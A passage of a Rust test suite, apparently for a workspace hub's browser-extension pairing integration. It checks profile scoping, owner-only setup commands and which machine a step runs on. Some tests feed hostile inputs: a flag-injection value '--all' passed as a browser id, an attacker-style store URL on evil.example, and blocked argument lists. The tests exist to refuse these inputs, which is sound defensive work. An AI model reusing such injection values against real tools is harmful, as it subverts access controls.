    assert!(pair.run.profile_env.get("BSK_HOME").is_some_and(|v| v == "{shared_dir}"), "one `bsk` service per machine: {:?}", pair.run.profile_env);
    assert_eq!(asked.await.unwrap().unwrap()["output"]["kind"], "done");
    // A clipboard that could not take it: the link comes back to this screen.
    let asked = w.pair_cmd(json!({ "integration": "your-browser", "step": "start", "host_proof": proof }));
    w.studio_answers(IntegrationResult::HostChecked { on_host: true }).await;
    w.studio_answers(IntegrationResult::PairStarted { copied_on_host: false, expires_at: 7, pair_link: Some(PairLink("ws://127.0.0.1:52800/#bsk-local.v1.ONE".into())) }).await;
    let answer = asked.await.unwrap().unwrap();
    assert!(answer.to_string().contains("bsk-local.v1.ONE"), "{answer}");

    // An id that could be a flag is refused before anything.
    let said = w.pair_cmd(json!({ "integration": "your-browser", "step": "revoke", "browser_id": "--all" })).await.unwrap().unwrap_err();
    assert!(refused(said.clone()).contains("browser"), "{said}");

    // The store page is the manifest's, never the client's.
    let asked = w.pair_cmd(json!({ "integration": "your-browser", "step": "open_store", "browser": "chrome", "url": "https://evil.example/x", "host_proof": proof }));
    w.studio_answers(IntegrationResult::HostChecked { on_host: true }).await;
    let open = w.studio_answers(IntegrationResult::StoreOpened { ok: true, reason: None }).await;
    let IntegrationOp::ExtensionPairOpenStore { browser, url, .. } = &open.op else { panic!("{:?}", open.op) };
    assert_eq!(browser, "chrome");
    assert!(url.starts_with("https://chromewebstore.google.com/"), "{url}");
    assert!(asked.await.unwrap().is_ok());

    // The checklist (a read), the live test, a revoke and a cancel are the
    // owner's from anywhere: no proof asked.
    let asked = w.pair_read(json!({ "integration": "your-browser", "step": "poll" }));
    let poll = w.studio_answers(IntegrationResult::PairStatus(ExtensionPairStatus { helper_installed: true, detected_browsers: vec!["chrome".into()], ..ExtensionPairStatus::default() })).await;
    assert!(matches!(poll.op, IntegrationOp::ExtensionPairPoll { .. }));
    assert_eq!(asked.await.unwrap().unwrap()["detected_browsers"], json!(["chrome"]));
    let asked = w.pair_cmd(json!({ "integration": "your-browser", "step": "test", "browser_id": "b-1" }));
    let test = w.studio_answers(IntegrationResult::PairTested { ok: true, reason: None }).await;
    assert!(matches!(&test.op, IntegrationOp::ExtensionPairTest { browser_id: Some(b), .. } if b == "b-1"));
    assert!(asked.await.unwrap().is_ok());
    let asked = w.pair_cmd(json!({ "integration": "your-browser", "step": "revoke", "browser_id": "b-1" }));
    let revoke = w.studio_answers(IntegrationResult::PairRevoked { ok: true, reason: None }).await;
    assert!(matches!(&revoke.op, IntegrationOp::ExtensionPairRevoke { browser_id: Some(b), .. } if b == "b-1"));
    assert!(asked.await.unwrap().is_ok());
    let asked = w.pair_cmd(json!({ "integration": "your-browser", "step": "cancel", "remove_helper": true }));
    let cancel = w.studio_answers(IntegrationResult::PairCancelled { ok: true, reason: None }).await;
    assert!(matches!(cancel.op, IntegrationOp::ExtensionPairCancel { remove_helper: true, .. }));
    assert!(asked.await.unwrap().is_ok());
    // A failed step says why.
    let asked = w.pair_cmd(json!({ "integration": "your-browser", "step": "test" }));
    w.studio_answers(IntegrationResult::PairTested { ok: false, reason: Some("the browser did not answer".into()) }).await;
    assert!(refused(asked.await.unwrap().unwrap_err()).contains("did not answer"));
}

/// A live test that fails because the browser's pairing is gone signs its
/// profile out, so it is offered to pair again. A profile moved to another
/// machine while that was read is left as it stands: what was found is of
/// the machine it left.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_lost_pairing_signs_its_profile_out_but_never_one_moved_meanwhile() {
    use pill_proto::integrations_exec::ExtensionPairStatus;
    let mut w = World::open("integrations-proxy-pair-lost", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let (studio, laptop) = (w.studio_id.clone(), w.laptop_id.clone());
    w.client.done("integration.connect", json!({ "integration_id": "your-browser", "default_node": studio }));
    // Neither browser is among those the helper still keeps paired.
    let gone = || IntegrationResult::PairStatus(ExtensionPairStatus { helper_installed: true, daemon_running: true, paired_ids: Some(vec!["another".into()]), ..ExtensionPairStatus::default() });
    let failed = || IntegrationResult::PairTested { ok: false, reason: Some("the browser did not answer".into()) };
    for (slug, moves) in [("chrome", false), ("brave", true)] {
        let id = w.client.created(
            "integration.profile_add",
            json!({ "integration_id": "your-browser", "name": slug, "slug": slug, "account_label": slug, "capability_tier": "standard", "node": studio, "fields": { "browser_id": format!("b-{slug}") } }),
        );
        w.hub.signed_in(&id);
        let asked = w.pair_cmd(json!({ "integration": "your-browser", "step": "test", "profile": slug }));
        let test = w.studio_answers(failed()).await;
        assert!(matches!(&test.op, IntegrationOp::ExtensionPairTest { browser_id: Some(b), .. } if *b == format!("b-{slug}")), "{:?}", test.op);
        // Which browsers are still paired is read next, on the machine the
        // profile stood on; one is moved before that is answered.
        let read = tokio::time::timeout(QUICK, w.studio.until("the pairings read", order_of)).await.expect("the pairings are read");
        assert!(matches!(read.op, IntegrationOp::ExtensionPairPoll { .. }), "{:?}", read.op);
        if moves {
            w.client.done("integration.profile_update", json!({ "profile": id, "node": laptop }));
        }
        w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: read.id.clone(), result: gone() })).await;
        assert!(asked.await.unwrap().is_err(), "the failed test says so either way");
        let row = w.client.get("row", json!({ "kind": "integration_profile", "id": id }))["row"].clone();
        assert_eq!(row["auth_state"] == "expired", !moves, "{slug}: {row}");
    }
}

/// Every browser profile of a machine shares one `bsk` service: a thread's
/// call goes there in its own profile's browser, its sessions kept under the
/// profile's and the thread's name, and one that names no session, or an
/// empty one, never finds another profile's (`#84271` P2-3).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_threads_browser_calls_keep_to_the_profile_they_name() {
    let mut w = World::open("integrations-proxy-browser-scope", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.client.done("integration.connect", json!({ "integration_id": "your-browser", "default_node": studio }));
    for slug in ["chrome", "brave"] {
        let id = w.client.created(
            "integration.profile_add",
            json!({ "integration_id": "your-browser", "name": slug, "slug": slug, "account_label": slug, "capability_tier": "standard", "node": studio, "fields": { "browser_id": format!("b-{slug}") } }),
        );
        w.hub.signed_in(&id);
    }
    w.grant("your-browser", "standard");
    let thread = w.thread.clone();
    for slug in ["chrome", "brave"] {
        for args in [&["snapshot"][..], &["open", "--session", "", "https://x.example"], &["open", "--session", "s-1", "https://x.example"], &["video", "list"]] {
            let call = w.call(EXEC_TOOL, json!({ "integration": "your-browser", "profile": slug, "args": args })).await;
            let order = w.studio_runs("ok\n").await;
            let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
            assert_eq!(run.profile_env.get("BSK_SCOPE"), Some(&format!("pill.dev.pill.your-browser.{slug}.{thread}")), "{args:?}");
            assert!(run.arg_bindings.iter().all(|bound| bound.value == format!("b-{slug}")), "{:?}", run.arg_bindings);
            // What the studio runs, as it fills the words in itself.
            let ran = pill_proto::integrations_exec::bind_args(&run.arg_bindings, &run.prefix_args, &run.fixed_args, &run.argv).unwrap();
            assert_eq!(ran.iter().any(|word| *word == format!("b-{slug}")), args[0] != "snapshot", "{ran:?}");
            assert_eq!(w.result(&call).await.error, None);
        }
    }
    for args in [&["snapshot", "--scope", "pill.dev.pill.your-browser.chrome"][..], &["close", "--all"], &["status", "--json"], &["ledger", "status"], &["record", "start"], &["record", "stop"]] {
        assert!(w.refused(EXEC_TOOL, json!({ "integration": "your-browser", "profile": "brave", "args": args })).await.contains("blocked"), "{args:?}");
    }
}

/// A live test opens a window in any connected browser, paired or not: one
/// that passes signs its profile in only where the browser tested is paired
/// (Wave L7-B). A profile bound to a browser that is not is signed out, or
/// left so; one not bound yet, as a new browser's is while it is set up, is
/// left unchecked until the browser it tests is paired. One paired again with
/// another browser tests that one while still bound to the one before.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_passed_test_signs_a_profile_in_only_where_its_browser_is_paired() {
    use pill_proto::integrations_exec::{ConnectedBrowser, ExtensionPairStatus};
    let mut w = World::open("integrations-proxy-pair-unpaired", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.client.done("integration.connect", json!({ "integration_id": "your-browser", "default_node": studio }));
    // `b-1` is connected; `paired` are those the helper keeps paired.
    let pairings = |paired: &[&str]| {
        let browsers = vec![ConnectedBrowser { browser_id: Some("b-1".into()), paired: paired.contains(&"b-1"), ..ConnectedBrowser::default() }];
        IntegrationResult::PairStatus(ExtensionPairStatus { helper_installed: true, daemon_running: true, extension_connected: true, paired: !paired.is_empty(), browsers, paired_ids: Some(paired.iter().map(|id| (*id).to_owned()).collect()), ..ExtensionPairStatus::default() })
    };
    let unread = || IntegrationResult::Refused { reason: "the helper did not answer".into() };
    // The browser the profile is bound to (`b-1` is tested), whether it was
    // signed in, what the pairings read after the test say, and how it then
    // stands.
    let cases = [
        ("signed-out", Some("b-1"), false, pairings(&["another"]), "expired"),
        ("signed-in", Some("b-1"), true, pairings(&["another"]), "expired"),
        ("paired", Some("b-1"), false, pairings(&["b-1"]), "ok"),
        ("unread", Some("b-1"), false, unread(), "unchecked"),
        ("setup-unpaired", None, false, pairings(&["another"]), "unchecked"),
        ("setup-paired", None, false, pairings(&["b-1"]), "ok"),
        ("again-unpaired", Some("b-0"), false, pairings(&["another"]), "expired"),
        ("again-paired", Some("b-0"), false, pairings(&["b-1"]), "ok"),
    ];
    for (slug, bound, signed_in, read, stands) in cases {
        let fields = bound.map_or_else(|| json!({}), |id| json!({ "browser_id": id }));
        let id = w.client.created("integration.profile_add", json!({ "integration_id": "your-browser", "name": slug, "slug": slug, "account_label": slug, "capability_tier": "standard", "node": studio, "fields": fields }));
        if signed_in {
            w.hub.signed_in(&id);
        }
        let asked = w.pair_cmd(json!({ "integration": "your-browser", "step": "test", "profile": slug, "browser_id": "b-1" }));
        w.studio_answers(IntegrationResult::PairTested { ok: true, reason: None }).await;
        let poll = w.studio_answers(read).await;
        assert!(matches!(poll.op, IntegrationOp::ExtensionPairPoll { .. }), "{slug}: {:?}", poll.op);
        assert!(asked.await.unwrap().is_ok(), "{slug}: the browser answered");
        let row = w.client.get("row", json!({ "kind": "integration_profile", "id": id }))["row"].clone();
        assert_eq!(row["auth_state"], stands, "{slug}: {row}");
    }
}

/// A new browser's checklist is read on a machine named outright, before
/// anything is connected there, so the sheet offers the browsers it has;
/// never on a machine that is not the workspace's or was removed, never
/// for a step that acts, and the store page of every Chromium browser is
/// the manifest's own.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_new_browsers_checklist_is_read_on_a_named_machine_before_anything_is_connected() {
    use pill_proto::integrations_exec::ExtensionPairStatus;
    let mut w = World::open("integrations-proxy-pair-before", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    // No connection: the poll names the studio and the studio is asked.
    let asked = w.pair_read(json!({ "integration": "your-browser", "step": "poll", "node": studio }));
    let poll = w.studio_answers(IntegrationResult::PairStatus(ExtensionPairStatus { detected_browsers: vec!["chrome".into(), "brave".into(), "dia".into()], ..ExtensionPairStatus::default() })).await;
    assert!(matches!(poll.op, IntegrationOp::ExtensionPairPoll { .. }), "{:?}", poll.op);
    assert_eq!(asked.await.unwrap().unwrap()["detected_browsers"], json!(["chrome", "brave", "dia"]));
    // `node_id` reads the same.
    let asked = w.pair_read(json!({ "integration": "your-browser", "step": "poll", "node_id": studio }));
    w.studio_answers(IntegrationResult::PairStatus(ExtensionPairStatus::default())).await;
    assert!(asked.await.unwrap().is_ok());
    // Not a machine's id, or one the workspace does not have: refused
    // before anything is asked.
    for node in ["not a node", "nod_01ARZ3NDEKTSV4RRFFQ69G5F01"] {
        let said = w.pair_read(json!({ "integration": "your-browser", "step": "poll", "node": node })).await.unwrap().unwrap_err();
        assert!(said.to_string().contains("machine"), "{node}: {said}");
    }
    // Named with a profile: refused (a profile keeps to its own machine).
    let said = w.pair_read(json!({ "integration": "your-browser", "step": "poll", "node": studio, "profile": "work" })).await.unwrap().unwrap_err();
    assert!(said.to_string().contains("invalid_arg"), "{said}");
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order", order_of)).await.is_err(), "nothing refused reached the studio");
    // A removed machine is none.
    w.client.done("node.revoke", json!({ "node": studio }));
    let said = w.pair_read(json!({ "integration": "your-browser", "step": "poll", "node": studio })).await.unwrap().unwrap_err();
    assert!(said.to_string().contains("removed") || said.to_string().contains("no machine"), "{said}");
    // The command never takes a machine: every step that acts keeps to
    // its connection, and there is none.
    let said = w.pair_cmd(json!({ "integration": "your-browser", "step": "test", "node": w.laptop_id.clone() })).await.unwrap().unwrap_err();
    assert!(said.to_string().contains("pick the machine"), "{said}");
}

/// Review 1 P2-6: a machine named outright is the owner's read alone.
/// Anyone else (a thread, a member who is not the owner) reading a new
/// browser's checklist on a named machine is refused before anything is
/// asked of it, by the read and by the command alike.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_named_machines_checklist_is_the_owners_read_alone() {
    use pill_hub::{Config, Hub, ManualClock};
    let scratch = Scratch::new("integrations-pair-node-owner");
    let data = scratch.dir.join("hub");
    std::fs::create_dir_all(&data).unwrap();
    let at = now_ms();
    let clock = std::sync::Arc::new(ManualClock::at(at));
    let config = Config::at(&data);
    let owner = pill_hub::record::init(&config.record_path(), "A workspace", "Its owner", clock.as_ref()).unwrap().to_string();
    let hub = Hub::start(config, clock).await.unwrap();
    let mut member = Client::connect(&hub.config.socket, json!({ "kind": "member", "member": owner, "key": hub.keys.local_key() }));
    member.harness("a-harness");
    let project = member.created("project.create", json!({ "name": "Shop" }));
    let thread = member.created("thread.create", json!({ "title": "Ops", "project": project, "harness": "a-harness" }));
    let node = "nod_01ARZ3NDEKTSV4RRFFQ69G5F01";
    // A thread's own read of it, with a machine named: the owner's alone.
    let mut agent = connect_thread(&hub, &thread_id(&thread), at);
    for named in [json!({ "node": node }), json!({ "node_id": node })] {
        let mut args = json!({ "integration": "your-browser", "step": "poll" });
        args.as_object_mut().unwrap().extend(named.as_object().unwrap().clone());
        // Held at the door: a thread's read of it is no tool of its own
        // (its own `integration_extension_pair` lets the node go, below).
        let refused = tokio::task::block_in_place(|| agent.try_get("read", json!({ "name": "integration.extension_pair", "args": args.clone() }))).unwrap_err();
        let said = refused.to_string();
        assert!(refused["ok"] == false && (said.contains("owner") || said.contains("not one of this thread's tools")), "{args}: {refused}");
    }
    // A member who is not the owner, by the command (a step that acts; the
    // checklist itself is only ever read): refused the same.
    let stranger: pill_proto::MemberId = pill_proto::IdGen::new().id(7);
    match hub.needs().commands.send_unrecorded(stranger, "p-node".into(), "integration.extension_pair".into(), json!({ "integration": "your-browser", "step": "test", "node": node }), Vec::new()).await {
        Some(Err(rejected)) => assert!(rejected.to_string().contains("owner"), "{rejected}"),
        other => panic!("a member who is not the owner never sets up an extension on a named machine: {other:?}"),
    }
    // And by the read, the checklist on a machine named outright: refused as
    // the owner's alone, before the machine is looked for. The owner's own
    // read of it goes on to say there is no such machine.
    for named in [json!({ "node": node }), json!({ "node_id": node })] {
        let mut args = json!({ "integration": "your-browser", "step": "poll" });
        args.as_object_mut().unwrap().extend(named.as_object().unwrap().clone());
        let read = |member: pill_proto::MemberId| {
            let (way, args) = (hub.way.clone(), args.clone());
            async move { pill_hub::integrations::client_extension_pair(&way, &pill_proto::Actor::Member { member }, &args).await.unwrap_err() }
        };
        let refused = read(pill_proto::IdGen::new().id(7)).await;
        assert!(refused.contains("owner's alone"), "{args}: {refused}");
        let asked = read(owner.parse().expect("the owner's id")).await;
        assert!(asked.contains("no machine"), "{args}: {asked}");
    }
}

/// Review 1 P2-6: a thread's own `integration_extension_pair` never names
/// a machine. Its `node` is let go before the read (`setup_tool`), so the
/// checklist read is the machine its setup is bound to (the profile's,
/// else the connection's), never the one it named; a step that acts keeps
/// to that machine too.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_threads_pair_steps_keep_to_the_bound_machine_whatever_node_it_names() {
    use pill_proto::integrations_exec::ExtensionPairStatus;
    let mut w = World::open("integrations-proxy-pair-thread-node", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let (studio, laptop) = (w.studio_id.clone(), w.laptop_id.clone());
    // Your Browser offers read-only and standard alone: made at standard.
    w.client.done("integration.connect", json!({ "integration_id": "your-browser", "default_node": studio }));
    let chrome = w.client.created("integration.profile_add", json!({ "integration_id": "your-browser", "name": "Chrome", "slug": "chrome", "account_label": "Chrome on the studio", "capability_tier": "standard" }));
    w.hub.signed_in(&chrome);
    w.grant("your-browser", "standard");
    for named in [json!({ "node": laptop }), json!({ "node_id": laptop })] {
        let mut args = json!({ "integration": "your-browser", "step": "poll" });
        args.as_object_mut().unwrap().extend(named.as_object().unwrap().clone());
        let call = w.call("integration_extension_pair", args.clone()).await;
        let order = w.studio_answers(IntegrationResult::PairStatus(ExtensionPairStatus { helper_installed: true, ..ExtensionPairStatus::default() })).await;
        assert!(matches!(order.op, IntegrationOp::ExtensionPairPoll { .. }), "{args}: {:?}", order.op);
        let result = w.result(&call).await;
        assert!(result.error.is_none(), "{args}: read on the bound machine, never refused for the node it named: {result:?}");
        assert!(result.content.contains("helper_installed"), "{}", result.content);
    }
    // A step that acts, naming the laptop: run on the studio all the same.
    let call = w.call("integration_extension_pair", json!({ "integration": "your-browser", "step": "test", "node": laptop })).await;
    let order = w.studio_answers(IntegrationResult::PairTested { ok: true, reason: None }).await;
    assert!(matches!(order.op, IntegrationOp::ExtensionPairTest { .. }), "{:?}", order.op);
    let _ = w.result(&call).await;
    assert!(tokio::time::timeout(Duration::from_millis(300), w.laptop.until("an order", order_of)).await.is_err(), "the machine a thread named was never asked");
}

/// Every Chromium browser Your Browser offers opens BrowserSkill's page on
/// the manifest's own store: Edge on Edge Add-ons, the rest on the Chrome
/// Web Store.
#[test]
fn every_chromium_browser_opens_the_manifests_own_store_page() {
    let raw: Value = serde_json::from_str(&std::fs::read_to_string(plugins().join("integrations/your-browser/pill-plugin.json")).unwrap()).unwrap();
    let stores = raw["auth"]["extension_pair"]["stores"].as_array().unwrap();
    let every = ["chrome", "edge", "arc", "brave", "vivaldi", "opera", "opera_gx", "chromium", "helium", "comet", "chrome_beta", "chrome_canary"];
    assert_eq!(stores.iter().map(|s| s["browser"].as_str().unwrap()).collect::<Vec<_>>(), every);
    let catalog = Catalog::load(&plugins());
    let entry = catalog.get("your-browser").unwrap();
    for browser in every {
        let url = entry.store_url(browser).unwrap_or_else(|| panic!("{browser} has a store page"));
        let want = if browser == "edge" { "https://microsoftedge.microsoft.com/addons/" } else { "https://chromewebstore.google.com/detail/hhcmgoofomhgciiibhipgmgkgnoenaoi" };
        assert!(url.starts_with(want), "{browser}: {url}");
    }
    assert_eq!(entry.store_url("dia"), None, "Dia is set up locally, never from a store");
}

type Line = tokio_tungstenite::WebSocketStream<tokio_tungstenite::MaybeTlsStream<tokio::net::TcpStream>>;

/// A screen on the hub's feed (`pill_sync::Feed`): what it is sent, kept.
struct Screen {
    line: Line,
    frames: Vec<pill_proto::client::FeedFrame>,
}

impl Screen {
    async fn dial(address: &str, token: &str) -> Screen {
        let (line, _) = tokio_tungstenite::connect_async(format!("ws://{address}")).await.expect("the feed's port");
        let mut screen = Screen { line, frames: Vec::new() };
        screen.say(json!({ "t": "hello", "token": token })).await;
        assert!(screen.until(|s| s.frames.iter().any(|f| matches!(f, pill_proto::client::FeedFrame::Welcome(_)))).await, "welcomed");
        screen
    }

    async fn say(&mut self, frame: Value) {
        use futures_util::SinkExt;
        let frame: pill_proto::client::ClientFrame = serde_json::from_value(frame).expect("a client's frame");
        self.line.send(tokio_tungstenite::tungstenite::Message::Binary(pill_sync::codec::encode(&frame, pill_sync::codec::Packing::default()).to_vec())).await.expect("sent");
    }

    async fn until(&mut self, done: impl Fn(&Screen) -> bool) -> bool {
        use futures_util::StreamExt;
        let end = std::time::Instant::now() + QUICK;
        while !done(self) {
            let left = end.saturating_duration_since(std::time::Instant::now());
            if left.is_zero() {
                return false;
            }
            match tokio::time::timeout(left, self.line.next()).await {
                Ok(Some(Ok(tokio_tungstenite::tungstenite::Message::Binary(bytes)))) => self.frames.push(pill_sync::codec::decode(&bytes, 64 << 20).expect("a frame")),
                Ok(Some(Ok(_))) => {}
                Ok(None | Some(Err(_))) => panic!("the feed closed the line"),
                Err(_) => return done(self),
            }
        }
        true
    }

    /// The answer to command `id`: its output, or why it was refused.
    fn answer(&self, id: &str) -> Option<Result<Value, String>> {
        use pill_proto::client::FeedFrame;
        self.frames.iter().find_map(|frame| match frame {
            FeedFrame::Done(done) if done.id == id => Some(Ok(serde_json::to_value(&done.output).unwrap())),
            FeedFrame::Refused(refused) if refused.id == id => Some(Err(refused.reason.clone())),
            _ => None,
        })
    }

    /// The answer to read `req`: its JSON, or why it failed.
    fn got(&self, req: u64) -> Option<Result<Value, String>> {
        use pill_proto::client::FeedFrame;
        self.frames.iter().find_map(|frame| match frame {
            FeedFrame::ReadGot(got) if got.req == req => Some(Ok(got.answer.clone())),
            FeedFrame::Failed(failed) if failed.req == req => Some(Err(failed.reason.clone())),
            _ => None,
        })
    }

    async fn command(&mut self, id: &str, args: Value) {
        self.say(json!({ "t": "cmd", "id": id, "name": "integration.extension_pair", "args": args })).await;
    }

    async fn answered(&mut self, id: &str) -> Result<Value, String> {
        let id = id.to_owned();
        assert!(self.until(|s| s.answer(&id).is_some()).await, "`{id}` was answered");
        self.answer(&id).unwrap()
    }

    async fn read(&mut self, req: u64, args: Value) -> Result<Value, String> {
        self.say(json!({ "t": "get", "req": req, "what": "read", "name": "integration.extension_pair", "args": args })).await;
        assert!(self.until(|s| s.got(req).is_some()).await, "read {req} was answered");
        self.got(req).unwrap()
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_screen_sets_up_an_extension_through_the_feed_and_the_read_only_reads() {
    use pill_proto::integrations_exec::ExtensionPairStatus;
    let mut w = World::open("integrations-proxy-feed", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.client.done("integration.connect", json!({ "integration_id": "your-browser", "default_node": studio }));
    let paired = w.hub.cli(&["device", "The studio's own screen"]);
    assert_eq!(paired["ok"], true, "{paired}");
    let address = w.client.get("status", json!({}))["clients_address"].as_str().expect("where screens dial").to_owned();
    let mut screen = Screen::dial(&address, paired["token"].as_str().unwrap()).await;
    let proof = "ef".repeat(32);

    // No proof, from a screen: refused before the studio is asked.
    screen.command("s-1", json!({ "integration": "your-browser", "step": "start" })).await;
    assert!(screen.answered("s-1").await.unwrap_err().contains("Open Pill on the studio"));
    // A proof the studio says is not its own.
    screen.command("s-2", json!({ "integration": "your-browser", "step": "start", "host_proof": proof })).await;
    w.studio_answers(IntegrationResult::HostChecked { on_host: false }).await;
    assert!(screen.answered("s-2").await.unwrap_err().contains("Open Pill on the studio"));
    // Its own: started, through the feed's held-aside lane.
    screen.command("s-3", json!({ "integration": "your-browser", "step": "start", "host_proof": proof })).await;
    w.studio_answers(IntegrationResult::HostChecked { on_host: true }).await;
    let start = w.studio_answers(IntegrationResult::PairStarted { copied_on_host: true, expires_at: 1, pair_link: None }).await;
    assert!(matches!(start.op, IntegrationOp::ExtensionPairStart { .. }));
    assert_eq!(screen.answered("s-3").await.unwrap()["kind"], "done");
    // The same id again is the first answer: nothing is asked twice.
    screen.command("s-3", json!({ "integration": "your-browser", "step": "start", "host_proof": proof })).await;
    // A revoke that names no browser and does not ask for all: refused.
    screen.command("s-4", json!({ "integration": "your-browser", "step": "revoke" })).await;
    assert!(screen.answered("s-4").await.unwrap_err().contains("invalid_arg"));

    // The read reads the checklist alone.
    let asked = tokio::spawn(async move {
        let got = screen.read(1, json!({ "integration": "your-browser", "step": "poll" })).await;
        (screen, got)
    });
    w.studio_answers(IntegrationResult::PairStatus(ExtensionPairStatus { helper_installed: true, ..ExtensionPairStatus::default() })).await;
    let (mut screen, got) = asked.await.unwrap();
    assert_eq!(got.unwrap()["helper_installed"], true);
    for step in ["start", "revoke", "test", "cancel", "open_store"] {
        let refused = screen.read(10, json!({ "integration": "your-browser", "step": step, "host_proof": proof, "all": true })).await;
        assert!(refused.as_ref().unwrap_err().contains("command"), "{step}: {refused:?}");
        screen.frames.clear();
    }
    assert!(tokio::time::timeout(Duration::from_millis(500), w.studio.until("an order", order_of)).await.is_err(), "no read ran a step");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn only_the_owner_sets_up_an_extension_and_other_commands_pass_through() {
    use pill_hub::{Config, Hub, ManualClock};
    let scratch = Scratch::new("integrations-pair-owner");
    let data = scratch.dir.join("hub");
    std::fs::create_dir_all(&data).unwrap();
    let clock = std::sync::Arc::new(ManualClock::at(now_ms()));
    let config = Config::at(&data);
    let _owner = pill_hub::record::init(&config.record_path(), "A workspace", "Its owner", clock.as_ref()).unwrap();
    let hub = Hub::start(config, clock).await.unwrap();
    let needs = hub.needs();
    let stranger: pill_proto::MemberId = pill_proto::IdGen::new().id(7);
    let args = json!({ "integration": "your-browser", "step": "cancel" });
    match needs.commands.send_unrecorded(stranger.clone(), "p-1".into(), "integration.extension_pair".into(), args, Vec::new()).await {
        Some(Err(rejected)) => assert!(rejected.to_string().contains("owner"), "{rejected}"),
        other => panic!("a member who is not the owner never sets up an extension: {other:?}"),
    }
    // Wave B's setup commands are the owner's alone too.
    for name in [
        "integration.install",
        "integration.profile_secret_set",
        "integration.profile_import",
        "integration.profile_secret_clear",
        "integration.profile_test",
        "integration.owner_step",
        "integration.owner_step_start",
        "integration.owner_step_poll",
        "integration.owner_step_input",
        "integration.owner_step_cancel",
        "integration.open_privacy_pane",
        "integration.remote_mcp_oauth_start",
        "integration.remote_mcp_oauth_poll",
        "integration.remote_mcp_oauth_finish",
        "integration.remote_mcp_oauth_cancel",
    ] {
        match needs.commands.send_unrecorded(stranger.clone(), format!("p-{name}"), name.into(), json!({ "integration_id": "aws", "profile_id": "work", "secrets": { "secret_access_key": "x" }, "session_id": "ostep_x", "flow_id": "rmo_x" }), Vec::new()).await {
            Some(Err(rejected)) => assert!(rejected.to_string().contains("owner"), "{name}: {rejected}"),
            other => panic!("{name}: a member who is not the owner never sets an integration up: {other:?}"),
        }
    }
    // So are the owner's own plugins.
    for name in ["integration.plugin_check", "integration.plugin_add", "integration.plugin_approve", "integration.plugin_remove", "integration.plugin_update"] {
        match needs.commands.send_unrecorded(stranger.clone(), format!("p-{name}"), name.into(), json!({ "file": "/home/sam/w/pill-plugin.json", "node": "nod_01ARZ3NDEKTSV4RRFFQ69G5F01", "plugin": "com.example.w" }), Vec::new()).await {
            Some(Err(rejected)) => assert!(rejected.to_string().contains("owner"), "{name}: {rejected}"),
            other => panic!("{name}: a member who is not the owner never adds a plugin: {other:?}"),
        }
    }
    assert!(needs.commands.send_unrecorded(stranger, "p-2".into(), "project.create".into(), json!({ "name": "x" }), Vec::new()).await.is_none(), "a record command is left to `apply`");
}

// ---------------------------------------------------- the manifest's levels

/// A copy of GitHub's manifest as another integration (`dev.pill.<id>`),
/// offering only `tiers`, with `read_only` listing `listed` where given,
/// opted in for other machines.
fn levelled(plugins: &Path, id: &str, tiers: &[&str], listed: Option<Value>) {
    let mut manifest: Value = serde_json::from_str(&std::fs::read_to_string(self::plugins().join("integrations").join("github").join("pill-plugin.json")).unwrap()).unwrap();
    manifest["id"] = json!(format!("dev.pill.{id}"));
    manifest["name"] = json!(format!("Levelled {id}"));
    manifest["runtime"]["capability_tiers"] = json!(tiers);
    manifest["runtime"]["proxy_allowed"] = json!(true);
    // These copies test the levels, not GitHub's contract adapters, whose
    // ops their narrowed levels no longer offer.
    manifest.as_object_mut().unwrap().remove("provides");
    manifest.as_object_mut().unwrap().remove("adapters");
    // Nor its flags held to one level, which needs that level offered and
    // one above it.
    manifest["runtime"]["blocked_flags"].as_array_mut().unwrap().retain(|flag| flag.get("tier").is_none());
    // Only the lists the test gives: never GitHub's own, whose levels
    // these copies do not offer.
    manifest["auth"].as_object_mut().unwrap().remove("permissions");
    match listed {
        Some(listed) => manifest["runtime"]["tier_subcommands"] = json!({ "read_only": listed }),
        None => {
            manifest["runtime"].as_object_mut().unwrap().remove("tier_subcommands");
        }
    }
    let to = plugins.join("integrations").join(id);
    std::fs::create_dir_all(&to).unwrap();
    std::fs::write(to.join("pill-plugin.json"), manifest.to_string()).unwrap();
}

fn refusal(refused: Value) -> String {
    refused.to_string()
}

/// `itm_01M9VBYPTN7VYD92D0E50XNNE6`: an integration is held to the levels
/// its manifest offers (`runtime.capability_tiers`) at every choke point:
/// a profile, a place's access, a request and a run. A connection the
/// record kept before it kept them, with a `standard` profile and grant
/// from then, is brought to the manifest as the hub starts (`#68009`).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
